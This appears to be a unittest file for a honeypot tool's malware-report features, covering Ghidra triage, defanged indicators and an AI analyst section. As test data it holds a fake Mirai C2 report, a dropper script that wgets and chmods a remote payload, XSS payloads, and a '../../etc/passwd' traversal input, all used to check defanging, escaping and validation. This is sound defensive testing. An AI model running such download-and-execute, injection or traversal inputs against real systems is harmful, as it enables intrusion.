# SPDX-License-Identifier: GPL-2.0-or-later
# Copyright (C) 2026 The LanPulse authors
"""The redesigned captured-file view: the Deep analysis list, and the one-file analysis report that carries
static triage, indicators, Ghidra's results and the AI analyst's investigation."""
import json
import pathlib
import sys
import tempfile
import time
import types
import unittest

ROOT = pathlib.Path(__file__).resolve().parent.parent
sys.path.insert(0, str(ROOT))
sys.path.insert(0, str(ROOT / "tests"))

import ghidralook
import reports
from test_reports import fake_nm

GHIDRA = {
    "status": "done", "analyzed_at": time.time() - 60, "seconds": 41,
    "iocs": {"ips": [{"value": "5.175.221.19", "defanged": "5.175.221[.]19"}], "domains": [{"value": "cnc.example.st", "defanged": "cnc.example[.]st", "source": "decrypted string table"}], "urls": []},
    "report": {
        "ghidra_version": "12.1.4", "function_count": 412, "imports": [], "language": "",
        "program": {"format": "ELF", "language": "ARM:LE:32:v7", "compiler": "default"},
        "functions": [{"name": "FUN_00008218", "address": "00008218", "score": 20, "why": ["calls socket, connect"]},
                      {"name": "FUN_00008a40", "address": "00008a40", "score": 9, "why": ["reads commands"]},
                      {"name": "FUN_00001000", "address": "00001000", "score": 0, "why": []}],
        "strings": [{"address": "0001c204", "value": "5.175.221.19", "used_by": ["FUN_00008218"]}],
        "kernel_calls": {"socket": 4, "connect": 2}, "syscall_table": "ARM EABI",
        "mirai_table": {"decrypted": True, "total": 3, "readable": 3, "key": "XOR 0xdeadbeef", "init_name": "table_init",
                        "domains": ["cnc.example.st"], "entries": [{"id": 0, "text": "cnc.example.st"}, {"id": 1, "text": "&&", "as_port": 9982}]},
        "decompiled": [{"name": "FUN_00008218", "address": "00008218", "truncated": False,
                        "c": "void FUN_00008218(void) {\n  connect(fd, \"5.175.221.19\", 9982);\n}"}],
    },
}
INVESTIGATION = {
    "state": "done", "provider": "ollama", "model": "qwen3.5:35b", "local": True, "question": "",
    "steps": [{"n": 1, "thought": "Start from the overview", "tool": "overview", "args": {}, "ok": True, "result": "412 functions"},
              {"n": 2, "thought": "Open the C2 routine", "tool": "decompile", "args": {"addr": "0x8218"}, "ok": True, "result": "..."}],
    "answer": "#### Summary\nA Mirai-style bot that connects to **5.175.221.19:9982**.\n\n#### What it does\n- `FUN_00008218` (C2 connect loop) retries.\n- Kills rivals.\n\n"
              "| Claim | Confidence |\n|---|---|\n| C2 is 5.175.221.19:9982 | High |\n",
}


class DeepList(unittest.TestCase):
    def test_listing_summarises_reports_and_marks_ai_and_the_queue(self):
        with tempfile.TemporaryDirectory() as t:
            nm = types.SimpleNamespace(data_dir=pathlib.Path(t), args=types.SimpleNamespace(demo=False), settings={})
            g = ghidralook.Ghidra(nm, pathlib.Path(t) / "samples")
            done, failed, queued = "a" * 64, "b" * 64, "c" * 64
            (g.reports / (done + ".json")).write_text(json.dumps(GHIDRA))
            (g.reports / (done + ".investigation.json")).write_text(json.dumps(INVESTIGATION))
            (g.reports / (failed + ".json")).write_text(json.dumps({"status": "failed", "error": "ran out of time"}))
            (g.reports / (done + ".index.json")).write_text("{}")   # not a report
            g.queue.append(queued)
            rows = {r["sha256"]: r for r in g.listing()}
            self.assertEqual(set(rows), {done, failed, queued})
            self.assertEqual(rows[done]["flagged"], 2)
            self.assertEqual(rows[done]["processor"], "ARM:LE:32:v7")
            self.assertTrue(rows[done]["ai"])
            self.assertTrue(rows[done]["string_table"])
            self.assertEqual(rows[failed]["status"], "failed")
            self.assertFalse(rows[failed]["ai"])
            self.assertEqual(rows[queued]["status"], "queued")
            self.assertEqual(g.listing()[0]["sha256"], queued)   # work in progress first
            # the summary is cached until the report changes
            (g.reports / (done + ".json")).write_text(json.dumps({**GHIDRA, "report": {**GHIDRA["report"], "functions": []}}))
            import os
            os.utime(g.reports / (done + ".json"), (time.time() + 5, time.time() + 5))
            self.assertEqual({r["sha256"]: r for r in g.listing()}[done]["flagged"], 0)


class SampleReport(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.nm = fake_nm(self.tmp.name)
        ok, self.sha = self.nm.honeyan.add_sample(
            b"#!/bin/sh\nwget http://203.0.113.50/x.sh -O /tmp/x\nchmod +x /tmp/x\n", {"ip": "203.0.113.9", "url": "http://203.0.113.50/x.sh"}, quiet=True)
        self.sample = self.nm.honeyan.sample(self.sha, scan_yara=False)

    def tearDown(self):
        self.tmp.cleanup()

    def test_everything_is_in_the_report_and_indicators_are_defanged(self):
        doc = reports.build_sample({**self.sample, "kind": "elf"}, GHIDRA, INVESTIGATION)
        out = reports.render_html(doc, {})
        for text in ("Why this score", "Indicators of compromise (defanged)", "Ghidra deep analysis", "Functions worth a look", "FUN_00008218",
                     "Decrypted string table", "XOR 0xdeadbeef", "Kernel calls", "Text the code uses", "AI analyst", "What the AI looked at",
                     "Open the C2 routine", "Appendix: decompiled code", "<h3>What it does</h3>", "<pre>", "port 9982?"):
            self.assertIn(text, out)
        self.assertNotIn("FUN_00001000", out)                      # score 0 is not flagged
        self.assertNotIn("**", out)                                 # Markdown is turned into structure, not printed
        self.assertNotIn("5.175.221.19", out)                       # every IP is defanged, in code too
        self.assertIn("5[.]175[.]221[.]19", out)
        self.assertNotIn("http://203.0.113.50", out)
        self.assertIn("<th>Claim</th>", out)                        # the answer's pipe table is a real table

    def test_without_ghidra_or_ai_the_report_says_so(self):
        out = reports.render_html(reports.build_sample(self.sample, None, {"state": "none"}), {})
        self.assertIn("Not applicable", out)
        self.assertIn("No step-by-step investigation", out)

    def test_hostile_text_in_the_ai_answer_is_escaped(self):
        inv = {**INVESTIGATION, "answer": "#### <script>alert(1)</script>\n- <img src=x onerror=alert(1)>"}
        out = reports.render_html(reports.build_sample(self.sample, GHIDRA, inv), {})
        self.assertNotIn("<script>alert", out)
        self.assertNotIn("<img", out)

    @unittest.skipUnless(reports.pdf_available(), "reportlab is optional")
    def test_pdf_with_code_blocks(self):
        data = reports.render_pdf(reports.build_sample({**self.sample, "kind": "elf"}, GHIDRA, INVESTIGATION), {"generated": "now", "version": "1", "network": "n"})
        self.assertTrue(data.startswith(b"%PDF"))

    def test_gather_sample_reads_the_live_objects_and_refuses_bad_hashes(self):
        self.nm.ghidra = types.SimpleNamespace(result=lambda sha: GHIDRA, evidence=lambda sha: None, reports=pathlib.Path(self.tmp.name))
        doc = reports.gather_sample(self.nm, self.sha)
        self.assertIn("Sample analysis", doc.title)
        with self.assertRaises(KeyError):
            reports.gather_sample(self.nm, "../../etc/passwd")
        with self.assertRaises(KeyError):
            reports.gather_sample(self.nm, "f" * 64)

    def test_malware_report_adds_ghidra_and_ai_summaries(self):
        doc = reports.build_malware(self.nm.honeyan.samples(10), [self.sample], None, 168, {self.sha: (GHIDRA, INVESTIGATION)})
        out = reports.render_html(doc, {})
        self.assertIn("Ghidra: ARM:LE:32:v7, 412 functions, 2 flagged", out)
        self.assertIn("AI analyst (AI-generated): A Mirai-style bot", out)


class Frontend(unittest.TestCase):
    def test_artifacts_has_a_deep_analysis_tab_and_the_view_keeps_every_section(self):
        html = (ROOT / "static" / "index.html").read_text()
        self.assertIn('data-hash-tab="deep"', html)
        js = (ROOT / "static" / "malwareview.js").read_text()
        view = js.split("async function showSample", 1)[1].split("\nfunction renderHashIntel", 1)[0]
        for part in ("potScoreEvidence", "potCameFrom", "potArchive", "potDeobfuscation", "potDecoded", "potYara", "potMalwareBazaar",
                     "potElf", "potGhidraBox", "potThreatAssessment", "data-view-file", "data-copy-hash", "vt_link", "data-export-iocs",
                     "payload_names", "ports", "credentials", "wallets", "data-sid", "strings", "potAiSampleRun", "potAiInvestigate",
                     "lpAiModelSelectHtml", "honeypot-sample.html"):
            self.assertIn(part, view)
        # a click on data-sha inside the detail reopens the file report, so the new controls must not carry it
        self.assertNotIn("data-sha=", view)
        self.assertIn("/api/ghidra/list", js)

    def test_captured_files_rows_show_ghidra_and_ai_status(self):
        js = (ROOT / "static" / "malwareview.js").read_text()
        badges = js.split("function potAnalysisBadges", 1)[1].split("\nfunction ", 1)[0]
        self.assertIn("data-deep-sha=", badges)          # opens Deep analysis, not the file report
        self.assertIn("Ghidra ✓", badges)
        self.assertIn("AI ✓", badges)
        self.assertIn("data-sample-analysis", js)
        app = (ROOT / "app.py").read_text()
        route = app.split('@app.get("/api/honeypot/samples")', 1)[1].split("@app.", 1)[0]
        self.assertIn("nm.ghidra.listing()", route)


if __name__ == "__main__":
    unittest.main()


CHECKED = {
    "claims": [{"confidence": "confirmed", "kind": "c2", "text": "Connects to 5.175.221.19 on port 9982.", "evidence": ["0x00008218", "0x0001c204"], "notes": []},
               {"confidence": "speculative", "kind": "persistence", "text": "Uses /dev/watchdog for persistence.", "evidence": ["0x0001c204"],
                "notes": ["Persistence needs a cited startup location."]}],
    "dropped": [{"text": "Steals wallets.", "notes": ["Dropped: it cites no evidence LanPulse has."]}],
    "not_enough_evidence": ["Whether it reached its operators."],
    "defensive_actions": ["Block outbound connections on ports 80, 443 and 9982", "Watch for processes reading /proc/net/tcp"],
    "model_check": "done",
}


class AiReport(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.nm = fake_nm(self.tmp.name)
        ok, self.sha = self.nm.honeyan.add_sample(b"\x7fELF" + b"\0" * 60 + b"/proc/net/tcp\0", {"ip": "203.0.113.9"}, quiet=True)
        self.sample = {**self.nm.honeyan.sample(self.sha, scan_yara=False), "kind": "elf", "families": ["Mirai-style IoT botnet"],
                       "iocs": {"ports": [23]}, "names": ["/tmp/x86"]}

    def tearDown(self):
        self.tmp.cleanup()

    def out(self, inv):
        return reports.render_html(reports.build_sample(self.sample, GHIDRA, inv), {})

    def test_guidance_comes_first_and_ai_parts_are_marked(self):
        out = self.out({**INVESTIGATION, "checked": CHECKED})
        self.assertLess(out.index("What to do"), out.index("Indicators of compromise"))
        self.assertLess(out.index("Indicators of compromise"), out.index("id='ai'"))
        self.assertIn("id='guidance'", out)
        self.assertIn("From LanPulse&#x27;s own evidence", out)
        self.assertIn("does not mean a real device", out)
        self.assertIn("Close Telnet", out)                       # Mirai hint gives the reboot and password advice
        self.assertIn("/tmp/x86", out)
        self.assertGreaterEqual(out.count("class='callout ai'"), 2)
        self.assertIn("Static analysis shows what a program can do, not what it did.", out)
        self.assertIn("and a second model pass", out)

    def test_ai_suggestions_are_checked_against_the_evidence(self):
        out = self.out({**INVESTIGATION, "checked": CHECKED})
        self.assertIn("Port 9982 is in the evidence", out)        # the decrypted table has it as a port
        self.assertIn("Ports 80, 443 do not appear in the evidence", out)
        self.assertIn("also blocks normal web traffic", out)
        self.assertIn("/proc/net/tcp is in the evidence", out)    # the file's own readable text has it
        self.assertIn("decrypted string table entry 1", out)

    def test_checked_findings_become_a_table_with_the_checks(self):
        out = self.out({**INVESTIGATION, "checked": CHECKED})
        for text in ("<th>Confidence</th>", "<th>LanPulse check</th>", "Speculative", "Persistence needs a cited startup location.",
                     "checked 3 claims: 1 confirmed, 0 likely, 1 speculative, 1 dropped",
                     "Not enough evidence", "Whether it reached its operators.", "Dropped by the evidence check",
                     "What it saw (start)", "412 functions", "0x00008218 (FUN_00008218)"):
            self.assertIn(text, out)
        self.assertNotIn("5.175.221.19", out)

    def test_old_investigation_without_checks_keeps_its_answer(self):
        out = self.out(INVESTIGATION)
        self.assertIn("<h3>What it does</h3>", out)
        self.assertIn("could not be checked separately", out)
        self.assertIn("class='callout ai'", out)

    @unittest.skipUnless(reports.pdf_available(), "reportlab is optional")
    def test_pdf_has_the_callouts(self):
        data = reports.render_pdf(reports.build_sample(self.sample, GHIDRA, {**INVESTIGATION, "checked": CHECKED}), {"generated": "now", "version": "1", "network": "n"})
        self.assertTrue(data.startswith(b"%PDF"))

    def test_finished_investigation_links_to_the_report(self):
        js = (ROOT / "static" / "malwareview.js").read_text()
        self.assertIn("function potInvestigateReportLinks", js)
        self.assertIn("potInvestigateReportLinks(sha)", js)
        self.assertIn("#guidance", js)
